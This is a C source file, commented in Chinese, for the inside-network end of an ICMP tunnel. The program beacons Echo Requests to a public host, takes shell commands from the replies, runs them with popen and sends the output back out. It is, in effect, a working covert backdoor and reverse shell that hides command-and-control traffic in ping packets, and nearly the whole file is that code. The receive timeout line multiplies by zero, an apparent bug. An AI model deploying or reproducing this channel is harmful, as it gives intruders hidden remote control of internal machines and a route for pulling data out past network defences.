/**
 * ICMP 隧道服务端（内网端）
 *
 * 工作模式：
 * 1. 主动向公网 client 发送心跳包 (Echo Request)
 * 2. 从 client 的 Echo Reply 中接收命令
 * 3. 执行命令后，通过下一次心跳返回结果
 *
 * 需要 root 权限运行
 */

#include "icmp_tunnel.h"
#include <signal.h>

#define HEARTBEAT_INTERVAL  5   // 心跳间隔（秒）

static volatile int g_running = 1;

void signal_handler(int sig) {
    (void)sig;
    g_running = 0;
    LOG_INFO("收到退出信号...");
}

/* ============ 服务端函数 ============ */

/**
 * 发送心跳包 (Echo Request)
 * 可携带数据（如命令执行结果）
 * 
 * @return 0 on success, -1 on error
 */
int send_heartbeat(int sock, const char* client_ip, uint16_t seq,
                   uint8_t cmd_type, const void* data, int data_len) {
    // 验证 data_len 在有效范围内 (0 到 MAX_PAYLOAD_SIZE)
    // 防止负数或超大值导致缓冲区溢出
    if (data_len < 0 || data_len > MAX_PAYLOAD_SIZE) {
        LOG_ERROR("Invalid data_len: %d (must be 0-%d)", data_len, MAX_PAYLOAD_SIZE);
        return -1;
    }
    
    // 确定实际要发送的数据长度（如果 data 为 NULL 或 data_len 为 0，则不发送数据）
    int payload_len = (data && data_len > 0) ? data_len : 0;
    int total_len = sizeof(struct icmphdr) + SELHDR_SIZE + payload_len;

    char *packet = (char*)calloc(1, total_len);
    if (!packet) {
        LOG_ERROR("calloc 失败");
        return -1;
    }

    // ICMP 头
    struct icmphdr *icmp = (struct icmphdr *)packet;
    icmp->type = ICMP_ECHO;
    icmp->code = 0;
    icmp->un.echo.id = htons(getpid() & 0xFFFF);
    icmp->un.echo.sequence = htons(seq);

    // 隧道协议头
    selhdr *hdr = (selhdr*)(packet + sizeof(struct icmphdr));
    hdr->cmd_type = cmd_type;
    hdr->seq_num = 0;
    hdr->total = 1;
    hdr->data_len = (uint16_t)payload_len;

    if (payload_len > 0) {
        memcpy(hdr->data, data, payload_len);
    }

    // 校验和
    icmp->checksum = calc_checksum(packet, total_len);

    // 目标地址
    struct sockaddr_in dest = { .sin_family = AF_INET };
    inet_pton(AF_INET, client_ip, &dest.sin_addr);

    if (sendto(sock, packet, total_len, 0,
               (struct sockaddr *)&dest, sizeof(dest)) < 0) {
        LOG_ERROR("sendto 失败: %s", strerror(errno));
        free(packet);
        return -1;
    }

    free(packet);
    return 0;
}

/**
 * 接收 Echo Reply（可能包含命令）
 * 
 * 返回值说明：
 * @return >0: 成功接收到的 payload 数据长度
 *          0: 超时或非隧道包（不是错误）
 *         -1: 系统错误（errno 已设置）
 */
int recv_reply(int sock, uint8_t* out_cmd_type, uint8_t* out_data,
               int max_len, int timeout_ms) {
    static uint16_t last_seq = 0xFFFF;  // 记录上一个包的 seq
    char recv_buf[RECV_BUF_SIZE];

    // 设置接收超时
    struct timeval tv = {
        .tv_sec = timeout_ms / 1000,
        .tv_usec = (timeout_ms % 1000) * 1000
    };
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));

    struct sockaddr_in from;
    socklen_t from_len = sizeof(from);

    int recv_len = recvfrom(sock, recv_buf, sizeof(recv_buf), 0,
                            (struct sockaddr *)&from, &from_len);
    if (recv_len < 0) {
        if (errno == EAGAIN || errno == EWOULDBLOCK) {
            return 0;  // 超时，不是错误
        }
        return -1;  // 系统错误
    }

    // 安全检查 1：验证包含完整 IP 头（最小 20 字节）
    if (recv_len < (int)sizeof(struct iphdr)) {
        return 0;  // 包太短，忽略
    }

    // 解析 IP 头
    struct iphdr *ip = (struct iphdr *)recv_buf;
    int ip_hdr_len = ip->ihl * 4;

    // 安全检查 2：验证 IP 头长度合法（20-60 字节，且不超过接收长度）
    // 防止恶意 ip->ihl 值导致越界访问
    if (ip_hdr_len < 20 || ip_hdr_len > recv_len) {
        return 0;  // IP 头长度无效，忽略
    }

    // 解析 ICMP 头
    struct icmphdr *icmp = (struct icmphdr *)(recv_buf + ip_hdr_len);

    // 只处理 Echo Reply 类型
    if (icmp->type != ICMP_ECHOREPLY) {
        return 0;
    }

    // 提取 seq 号并检查是否重复
    uint16_t current_seq = icmp->un.echo.sequence;
    if (current_seq == last_seq) {
        LOG_DEBUG("检测到重复的 Reply 包 (seq=%u)，已忽略", ntohs(current_seq));
        return 0;  // 重复包，忽略
    }
    last_seq = current_seq;  // 更新 last_seq

    // 计算 payload 起始位置（IP 头 + ICMP 头之后）
    int payload_offset = ip_hdr_len + sizeof(struct icmphdr);
    
    // 安全检查 3：验证 payload 偏移量不超过接收长度
    if (payload_offset > recv_len) {
        return 0;  // 偏移量无效，忽略
    }
    
    int payload_len = recv_len - payload_offset;

    // 安全检查 4：验证 payload 包含完整的隧道协议头
    if (payload_len < (int)SELHDR_SIZE) {
        return 0;  // payload 太短，不是隧道包
    }

    // 解析隧道协议头
    selhdr *hdr = (selhdr*)(recv_buf + payload_offset);
    *out_cmd_type = hdr->cmd_type;

    int data_len = hdr->data_len;
    
    // 安全检查 5：验证 data_len 不超过可用空间和输出缓冲区
    // 防止 memcpy 缓冲区溢出
    int available_space = payload_len - SELHDR_SIZE;
    if (data_len > available_space || data_len > max_len) {
        return 0;  // data_len 无效，忽略
    }
    
    // 复制数据到输出缓冲区
    if (data_len > 0) {
        memcpy(out_data, hdr->data, data_len);
    }

    return data_len;
}

/**
 * 执行命令
 * 
 * 返回值说明：
 * @return >0: 命令结果数据长度（成功）
 *          0: 无结果数据（成功，但无返回内容）
 *         -1: 错误（保留，当前未使用）
 */
int execute_command(uint8_t cmd_type, const uint8_t* cmd_data, int cmd_len,
                    uint8_t* out_result, int max_result_len) {
    switch (cmd_type) {
        case CMD_HEART:
            // 心跳响应，无需执行
            return 0;

        case CMD_TEXT: {
            // 步骤 1：安全复制命令字符串并确保 null 终止
            char cmd_str[MAX_PAYLOAD_SIZE + 1];
            
            // 限制复制长度，防止缓冲区溢出
            int safe_len = (cmd_len > MAX_PAYLOAD_SIZE) ? MAX_PAYLOAD_SIZE : cmd_len;
            memcpy(cmd_str, cmd_data, safe_len);
            cmd_str[safe_len] = '\0';  // 显式 null 终止，确保字符串安全

            LOG_INFO("收到文本命令: \"%s\" (len=%d)", cmd_str, safe_len);
            LOG_DEBUG("命令 hex:");
            hex_dump(cmd_data, safe_len);

            // 步骤 2：执行命令
            FILE* fp = popen(cmd_str, "r");
            if (fp == NULL) {
                perror("popen");
                return 0;
            }

            // 步骤 3：读取命令输出（使用固定大小缓冲区，限制到 MAX_PAYLOAD_SIZE）
            char result[MAX_PAYLOAD_SIZE];
            int total_read = 0;
            char line[256];

            // 逐行读取，直到缓冲区满或读取完成
            while (fgets(line, sizeof(line), fp) != NULL) {
                int line_len = strlen(line);
                int space_remaining = MAX_PAYLOAD_SIZE - total_read;
                
                if (space_remaining <= 0) {
                    break;  // 缓冲区已满
                }
                
                // 只复制能放下的部分
                int bytes_to_copy = (line_len < space_remaining) ? line_len : space_remaining;
                memcpy(result + total_read, line, bytes_to_copy);
                total_read += bytes_to_copy;
            }

            pclose(fp);  // 关闭进程句柄

            // 步骤 4：复制结果到输出缓冲区
            int output_len = (total_read > max_result_len) ? max_result_len : total_read;
            if (output_len > 0) {
                memcpy(out_result, result, output_len);
            }
            return output_len;
        }

        case CMD_CTRL: {
            LOG_INFO("收到控制命令");
            const char* ack = "ACK";
            int len = strlen(ack);
            memcpy(out_result, ack, len);
            return len;
        }

        default:
            return 0;
    }
}

/* ============ 主函数 ============ */

int main(int argc, char *argv[]) {
    if (argc < 2) {
        printf("ICMP 隧道服务端（内网端）\n\n");
        printf("Usage: %s <client_ip> [interval]\n\n", argv[0]);
        printf("  client_ip   公网客户端 IP 地址\n");
        printf("  interval    心跳间隔秒数 (默认: %d)\n", HEARTBEAT_INTERVAL);
        printf("\n示例: %s 1.2.3.4 5\n", argv[0]);
        return 1;
    }

    const char* client_ip = argv[1];
    int interval = (argc >= 3) ? atoi(argv[2]) : HEARTBEAT_INTERVAL;
    if (interval < 1) interval = 1;

    // 信号处理
    signal(SIGINT, signal_handler);
    signal(SIGTERM, signal_handler);

    LOG_INFO("=== ICMP 隧道服务端 (内网端) ===");
    LOG_INFO("公网客户端: %s", client_ip);
    LOG_INFO("心跳间隔: %d 秒", interval);
    LOG_INFO("按 Ctrl+C 退出");
    printf("\n");

    int sock = create_raw_socket();
    if (sock < 0) {
        return 1;
    }
    LOG_INFO("RAW socket 创建成功 (fd=%d)", sock);

    uint16_t seq = 0;
    uint8_t pending_result[MAX_PAYLOAD_SIZE] = {0};
    int pending_result_len = 0;
    uint8_t pending_cmd_type = CMD_HEART;

    while (g_running) {
        printf("\n");

        // 发送心跳（可能携带上次命令的结果）
        uint8_t send_type = (pending_result_len > 0) ? pending_cmd_type : CMD_HEART;
        void* send_data = (pending_result_len > 0) ? pending_result : NULL;
        int send_len = pending_result_len;

        LOG_DEBUG("[seq=%u] 发送心跳到 %s%s (pending_result_len=%d)", seq, client_ip,
                  (send_len > 0) ? " (携带结果)" : "", pending_result_len);

        if (send_heartbeat(sock, client_ip, seq++, send_type,
                           send_data, send_len) < 0) {
            LOG_ERROR("发送心跳失败");
            sleep(interval);
            continue;
        }

        // 清空已发送的结果
        LOG_DEBUG("清空 pending_result_len (之前=%d)", pending_result_len);
        pending_result_len = 0;

        // 等待 Reply（可能包含命令）
        // 超时时间设置为 interval + 5 秒，给网络延迟留出余地
        uint8_t recv_cmd_type = 0;
        uint8_t recv_data[MAX_PAYLOAD_SIZE] = {0};

        int recv_len = recv_reply(sock, &recv_cmd_type, recv_data,
                                  sizeof(recv_data), (interval + 5)*0 * 1000);

        if (recv_len > 0) {
            LOG_INFO("收到命令: cmd=%s, len=%d",
                     cmd_type_str(recv_cmd_type), recv_len);

            // 执行命令
            pending_result_len = execute_command(recv_cmd_type, recv_data, recv_len,
                                                 pending_result, sizeof(pending_result));
            pending_cmd_type = recv_cmd_type;

            LOG_DEBUG("命令执行完成，pending_result_len=%d", pending_result_len);
            if (pending_result_len > 0) {
                LOG_DEBUG("结果将随下次心跳发送");
            }
        } else if (recv_len == 0) {
            LOG_DEBUG("无命令（超时）");
        } else {
            LOG_WARN("接收出错");
        }

        // 如果没有立即收到回复，等待剩余时间
        if (recv_len <= 0) {
            sleep(interval);
        }
    }

    close(sock);
    LOG_INFO("服务端已退出");
    return 0;
}
